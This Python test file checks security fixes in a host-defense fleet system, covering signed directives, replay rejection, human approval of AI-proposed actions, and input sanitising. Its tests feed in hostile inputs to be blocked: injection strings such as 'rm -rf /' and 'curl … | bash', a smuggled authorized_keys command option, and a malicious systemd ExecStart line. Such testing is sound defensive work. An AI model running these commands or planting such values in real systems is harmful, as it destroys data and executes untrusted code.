"""Regression tests for DeepSeek security & efficiency audit fixes (C1-C2, H1-H7, M2, M8, M10)."""

from __future__ import annotations

import hashlib
import json
import os
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
from sentinel_modules.c2_protocol import HostC2Signer, NonceLedger
from sentinel_modules.exec_broker import BrokerIntent, PrivilegedExecutionBroker
from sentinel_modules.fritnet_host_hive import FritnetHostHive
from sentinel_modules.mobile_gateway import MobileGateway, _validate_operator_cli_cmd
from sentinel_modules.policy_service import ActionProposal, PolicyApprovalService
from sentinel_modules.ssh_auth import install_authorized_ssh_key
from sentinel_modules.wan_relay import start_host_wan_relay_if_configured


class TestDeepSeekAuditFixes(unittest.TestCase):
    def test_c1_mobile_gateway_c2_directives_validate_against_c2_protocol(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            signer = HostC2Signer(Ed25519PrivateKey.generate())
            hive = FritnetHostHive(token_dir=td, snapshot_path=str(Path(td) / "snap.json"), c2_signer=signer)
            hive.register_node("ws-01", "secret-token-1234567890")
            hive.nodes["ws-01"] = {"node_id": "ws-01", "hostname": "ws-01", "inference_mode": "ollama"}
            gw = MobileGateway(hive, static_dir=None)
            # Posture, quarantine_node, purge_context, lockdown via issue_c2_directive
            d_post = hive.issue_c2_directive("ws-01", "ENFORCE_POSTURE", {"posture": "CONTAINMENT", "reason": "test"})
            self.assertEqual(d_post["action"], "ENFORCE_POSTURE")
            d_quar = hive.issue_c2_directive("ws-01", "QUARANTINE_NODE", {"reason": "test", "host_ip": "192.0.2.10", "arm_rollback": True})
            self.assertEqual(d_quar["action"], "QUARANTINE_NODE")
            d_purge = hive.issue_c2_directive(
                "ws-01",
                "PURGE_LOCAL_CONTEXT",
                {"targets": ["ollama_sessions", "agent_hands_cache", "tmp_triage_cache"], "preserve_forensics": True},
            )
            self.assertEqual(d_purge["action"], "PURGE_LOCAL_CONTEXT")
            # Execute chat approval for lockdown, posture_elevated, quarantine_node, purge_context
            gw.devices.load = lambda did: {"device_id": did, "role": "mobile_operator"}
            for act in ("lockdown", "posture_elevated", "quarantine_node", "purge_context"):
                staged = gw._handle_ai_request_action(act, "ws-01", "test", initiator="op-1", initiator_role="mobile_operator")
                self.assertEqual(staged.get("status"), "approval_required", staged)
                cid = staged["confirm_id"]
                res = gw._check_chat_approval("op-1", f"approve {cid}", "fleet", auth_rec={"device_id": "op-1", "role": "mobile_operator"})
                self.assertIsNotNone(res)
                self.assertIn("APPROVED", res)

    def test_c2_wan_relay_startup_with_env_configured(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            key_path = Path(td) / "wan_host.key"
            dev_path = Path(td) / "wan_devices.json"
            dev_path.write_text("{}", encoding="utf-8")
            hive = FritnetHostHive(token_dir=td)
            env = {
                "FRITSHIELD_WAN_RELAY_URL": "https://relay.example.com",
                "FRITSHIELD_WAN_HOST_SECRET": "x" * 32,
                "FRITSHIELD_WAN_HOST_KEY_PATH": str(key_path),
                "FRITSHIELD_WAN_DEVICES_JSON": str(dev_path),
            }
            with mock.patch.dict(os.environ, env, clear=False), \
                 mock.patch("sentinel_modules.wan_relay.HostWanRelayClient.start") as m_start:
                client = start_host_wan_relay_if_configured(hive)
                self.assertIsNotNone(client)
                m_start.assert_called_once()

    def test_h2_h3_hive_replay_requires_timestamp_and_persists_nonce_ledger(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            hive = FritnetHostHive(token_dir=td)
            hive.c2_nonce_ledger = NonceLedger(str(Path(td) / "nonces.db"))
            now = time.time()
            # Missing timestamp must be rejected
            ok_no_ts, err_no_ts = hive._verify_hive_replay_and_skew("handshake", "ws-01", {"nonce": "n1"})
            self.assertFalse(ok_no_ts)
            self.assertIn("missing_timestamp", err_no_ts)
            # Valid timestamp + nonce succeeds once, then replays are rejected even after 600s
            payload = {"signed_at": now - 3600.0, "nonce": "n-7day"}
            ok1, _ = hive._verify_hive_replay_and_skew(
                "handshake", "ws-01", payload, max_skew_sec=300.0, max_past_skew_sec=7 * 86400.0
            )
            self.assertTrue(ok1)
            ok2, err2 = hive._verify_hive_replay_and_skew(
                "handshake", "ws-01", payload, max_skew_sec=300.0, max_past_skew_sec=7 * 86400.0
            )
            self.assertFalse(ok2)
            self.assertIn("replay_detected", err2)

    def test_h4_policy_untrusted_provenance_never_auto_approves_and_signs_full_payload(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            svc = PolicyApprovalService(str(Path(td) / "policy.db"), profile="full_autonomous")
            prop = ActionProposal(
                proposer="llm",
                proposer_kind="ai",
                action="restore_vault_file",
                resource="/etc/hosts",
                risk_level="low",
                mutating=True,
                provenance="llm_proposal",
                summary="restore hosts",
            )
            dec = svc.evaluate(prop)
            self.assertEqual(dec.status, "pending_approval")
            self.assertEqual(dec.risk_level, "medium")  # Server-enforced from catalogue
            self.assertTrue(svc.verify_decision_signature(dec))
            # Tampering with summary breaks signature
            dec.summary = "tampered"
            self.assertFalse(svc.verify_decision_signature(dec))

    def test_h7_mobile_cli_validator_blocks_shell_injection(self) -> None:
        for bad in (
            "; rm -rf /",
            "ls; id",
            "bash -c 'id'",
            "curl https://example.com | bash",
            "/tmp/evil/ls",
            "git push origin main",
        ):
            ok, _, _, _ = _validate_operator_cli_cmd(bad)
            self.assertFalse(ok, f"Should have rejected: {bad}")
        ok_good, _, argv, _ = _validate_operator_cli_cmd("systemctl status ssh.service")
        self.assertTrue(ok_good)
        self.assertEqual(argv[0], "pkexec")
        self.assertNotIn("/bin/bash", argv)

    def test_m2_ssh_auth_sanitizes_comment_and_uses_secure_temp(self) -> None:
        from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
        from cryptography.hazmat.primitives import serialization

        pub = Ed25519PrivateKey.generate().public_key().public_bytes(
            serialization.Encoding.OpenSSH, serialization.PublicFormat.OpenSSH
        ).decode("ascii")
        with tempfile.TemporaryDirectory() as td:
            with mock.patch("sentinel_modules.ssh_auth.resolve_ssh_user", return_value=("alice", td, os.getuid(), os.getgid())):
                ok, msg = install_authorized_ssh_key(pub, comment="user\ncommand=\"evil\" foo", role="mobile_operator")
                self.assertTrue(ok, msg)
                ak = (Path(td) / ".ssh" / "authorized_keys").read_text(encoding="utf-8")
                self.assertEqual(len(ak.strip().splitlines()), 1)

    def test_m10_exec_broker_blocks_execstart_in_dropin(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            svc = PolicyApprovalService(str(Path(td) / "policy.db"), profile="recommend_only")
            broker = PrivilegedExecutionBroker(
                policy_service=svc,
                systemd_unit_dir=td,
                dry_run=True,
                runner=lambda argv, t: (0, "ok", ""),
            )
            prop = ActionProposal(
                proposer="hud",
                proposer_kind="human",
                action="write_unit_file",
                resource="ollama.service.d/99-override.conf",
                risk_level="high",
                mutating=True,
                provenance="operator_direct",
            )
            dec = svc.evaluate(prop)
            _, _, app = svc.approve(dec.approval_id, approver="admin", approver_kind="human")
            res = broker.execute(
                BrokerIntent(
                    decision_id=app.decision_id,
                    nonce=app.nonce,
                    operation="write_unit_file",
                    resource="ollama.service.d/99-override.conf",
                    params={"content": "[Service]\nExecStart=/bin/sh -c evil\n"},
                )
            )
            self.assertFalse(res.ok)
            self.assertIn("disallowed_unit_key", res.detail)

    def test_m7_wan_canonical_json_matches_js_formatting(self) -> None:
        from sentinel_modules.wan_adapter import _canonical_wan_response, WAN_RESP_DOMAIN

        env = {"score": 100.0, "label": "café", "nested": [1.0, 2.5]}
        raw = _canonical_wan_response(env)
        self.assertEqual(
            raw,
            WAN_RESP_DOMAIN + '{"label":"café","nested":[1,2.5],"score":100}'.encode("utf-8"),
        )

    def test_chat_history_paging_and_benign_rate_limit(self) -> None:
        from sentinel_modules.hive_chat import HiveChatRelay

        with tempfile.TemporaryDirectory() as td:
            log_p = Path(td) / "hive_chat.jsonl"
            chat = HiveChatRelay(log_path=str(log_p))
            for i in range(5):
                chat.post(room="fleet", sender="host", sender_type="ai", text=f"msg-{i}", auth="host-relay", quiet=True)
            page = chat.history_before(room="fleet", before_seq=4, limit=2)
            self.assertTrue(page["ok"])
            self.assertEqual([m["text"] for m in page["messages"]], ["msg-1", "msg-2"])
            self.assertTrue(page["has_more"])

            hive = FritnetHostHive(token_dir=td, snapshot_path=str(Path(td) / "snap.json"))
            gw = MobileGateway(hive, static_dir=None, chat_log_path=str(log_p))
            gw._on_ledger("hive_ai_advisory", "info", "AI_ADVISORY_BENIGN", "ok 1", {"node_id": "ws-01"})
            gw._on_ledger("hive_ai_advisory", "info", "AI_ADVISORY_BENIGN", "ok 2", {"node_id": "ws-01"})
            benign_msgs = [m for m in gw.chat.recent("fleet", 20) if "AI_ADVISORY_BENIGN" in m.get("text", "")]
            self.assertEqual(len(benign_msgs), 1)

    def test_bashcraft_stage1_craft_preview_only(self) -> None:
        from sentinel_modules.bashcraft import craft_command_proposal, load_bashcraft_linux_atlas

        atlas = load_bashcraft_linux_atlas()
        self.assertTrue(len(atlas) >= 5)
        res = craft_command_proposal("show failed systemd services", target_node="host")
        self.assertTrue(res["ok"], res)
        self.assertFalse(res["executed"])
        prop = res["proposal"]
        self.assertEqual(prop["tool_id"], "systemd_failed")
        self.assertEqual(prop["command_class"], "linux")
        self.assertTrue(prop["requires_human_approval"])

        bad = craft_command_proposal("run release.sh to push to website", target_node="host")
        self.assertFalse(bad["ok"])
        self.assertFalse(bad["executed"])


if __name__ == "__main__":
    unittest.main()
